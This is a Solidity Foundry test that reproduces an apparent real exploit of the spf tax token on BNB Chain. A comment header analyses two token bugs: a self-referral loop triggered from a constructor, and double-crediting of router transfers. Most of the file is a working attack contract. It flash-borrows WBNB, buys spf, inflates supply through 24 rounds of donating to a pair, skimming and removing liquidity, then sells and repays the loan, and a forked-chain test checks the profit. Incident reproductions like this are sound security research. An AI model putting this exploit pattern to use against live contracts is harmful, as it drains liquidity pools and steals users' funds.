// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// @KeyInfo - Total Lost : ~2269.7 USD (spf/WBNB pair drained ~4.97028 WBNB; attacker profit ~2267.9 USD / 4.96638 WBNB)
// Attacker : https://bscscan.com/address/0x45926ea0d6dff852bd81971f05c79ff35e532222
// Attack Contract : https://bscscan.com/address/0x80f08dfca56c62c1b1728460d8841ba01a66db2b
// Vulnerable Contract : https://bscscan.com/address/0x176699157be458948ca1ddedee966ce0fd846e96 (spf token)
// Victim : https://bscscan.com/address/0x1e4476ea6d4ef35c68f2c977070f6141f5824b68 (spf/WBNB pair)
// Attack Tx : https://bscscan.com/tx/0x8b6c0f2ca21cb7397c754f97c59ac5c5e5cfdc5ec759e7adfe6894899d6ae4e1 (block 142232049, index 42)

// @Analysis
// spf is a tax token with two independent bugs in _beforeTokenTransfer.
// (1) Self-referral: when parentList[_to] is unset and both _from and _to "are not contracts", _to becomes
//     its own referrer (parentList[_to] = _from). During a contract's own constructor, extcodesize(this) is
//     still 0, so isContract(address(this)) is false even though it IS a contract. A contract that calls
//     spf.transfer(address(this), 0) from its own constructor therefore sets parentList[itself] = itself.
//     _takeInviterFee then walks that self-loop for all 12 referral levels on every future taxed transfer
//     into that contract, refunding it rate1(2%) + rate2(1%) + 10*rate3(0.3%) = 6% of the amount to itself.
// (2) Router double-credit: when the sender of a transfer is the PancakeRouter (isRoute[_from] == true) and
//     the transfer is not the main spf/USDT pair itself, _beforeTokenTransfer computes and *mints* the usual
//     5% fee shares (to the pair, dev and hold addresses) but then returns the *untaxed* `_amount`, so the
//     recipient is credited the full amount AND the fee buckets are credited again -- a clean 5% of total
//     supply is created from nothing on every router-mediated outbound transfer of spf.
// The exploit: (a) deploy a contract that self-refers in its constructor; (b) flash-loan WBNB and buy spf on
// the spf/WBNB pair (itself taxed, but 6% of that tax flows back via bug (1)); (c) repeatedly donate the
// held spf balance into the spf/USDT pair, skim() the untracked excess to the router, then call
// removeLiquidityETHSupportingFeeOnTransferTokens with a 1-wei-scale LP amount purely to make the router
// forward its current spf balance (now including the skimmed donation) back to the attacker through bug (2),
// compounding supply each round; (d) sell the inflated spf back into the spf/WBNB pair and repay the flash
// loan. Round count (24) and flash/buy amounts are the exact values decoded from the on-chain tx's calldata;
// the loop itself is reconstructed with PancakePair/PancakeRouter calls, not replayed calldata.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function withdraw(uint256) external;
}

interface IPancakeV3Pool {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakePair {
    function skim(address to) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function addLiquidityETH(
        address token,
        uint256 amountTokenDesired,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    ) external payable returns (uint256 amountToken, uint256 amountETH, uint256 liquidity);
    function removeLiquidityETHSupportingFeeOnTransferTokens(
        address token,
        uint256 liquidity,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountETH);
}

IWETH constant WBNB = IWETH(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20 constant SPF = IERC20(0x176699157BE458948Ca1DdedEE966ce0Fd846e96);
IERC20 constant PAIR_WBNB_LP = IERC20(0x1e4476Ea6d4Ef35C68f2c977070F6141F5824B68);
IPancakePair constant PAIR_USDT = IPancakePair(0x80f99f82D3f792B4Da0F82c721De1B316190c106);
IPancakeV3Pool constant V3_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849);
IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

contract SpfTokenAttacker {
    address immutable owner = msg.sender;

    uint256 constant FLASH_WBNB = 39_000_000_000_000_000_000;
    uint256 constant ROUNDS = 24;

    constructor() {
        // self-referral: extcodesize(address(this)) is still 0 here, so isContract(address(this)) == false
        SPF.transfer(address(this), 0);
    }

    function attack() external {
        bool wbnbIsToken0 = V3_POOL.token0() == address(WBNB);
        V3_POOL.flash(
            address(this),
            wbnbIsToken0 ? FLASH_WBNB : 0,
            wbnbIsToken0 ? 0 : FLASH_WBNB,
            ""
        );

        WBNB.transfer(owner, WBNB.balanceOf(address(this)));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata) external {
        require(msg.sender == address(V3_POOL));

        WBNB.approve(address(ROUTER), type(uint256).max);
        SPF.approve(address(ROUTER), type(uint256).max);
        PAIR_WBNB_LP.approve(address(ROUTER), type(uint256).max);

        address[] memory buyPath = new address[](2);
        (buyPath[0], buyPath[1]) = (address(WBNB), address(SPF));
        ROUTER.swapExactTokensForTokens(FLASH_WBNB - 0.01 ether, 0, buyPath, address(this), block.timestamp);

        // seed a dust LP balance on the spf/WBNB pair, just to have something to "remove" each round
        WBNB.withdraw(0.01 ether);
        ROUTER.addLiquidityETH{value: 0.01 ether}(
            address(SPF), SPF.balanceOf(address(this)) / 1000, 0, 0, address(this), block.timestamp
        );

        for (uint256 i = 0; i < ROUNDS; i++) {
            SPF.transfer(address(PAIR_USDT), SPF.balanceOf(address(this)));
            PAIR_USDT.skim(address(ROUTER));
            ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
                address(SPF), 1_000_000, 0, 0, address(this), block.timestamp
            );
        }

        address[] memory sellPath = new address[](2);
        (sellPath[0], sellPath[1]) = (address(SPF), address(WBNB));
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SPF.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp
        );

        WBNB.transfer(address(V3_POOL), FLASH_WBNB + (fee0 > 0 ? fee0 : fee1));
    }

    receive() external payable {}
}

contract SpfTokenExploit is Test {
    uint256 constant PROFIT_WBNB = 4_966_384_999_901_758_688; // on-chain transfer to the attacker EOA

    function setUp() public {
        vm.createSelectFork("bsc", 142_232_048);
        vm.roll(142_232_049);
        vm.warp(1_798_572_615);
    }

    function testExploit() public {
        uint256 before = WBNB.balanceOf(address(this));

        new SpfTokenAttacker().attack();

        uint256 profit = WBNB.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertApproxEqAbs(profit, PROFIT_WBNB, 1e16, "profit matches the on-chain transfer to the attacker EOA within dust");
    }
}
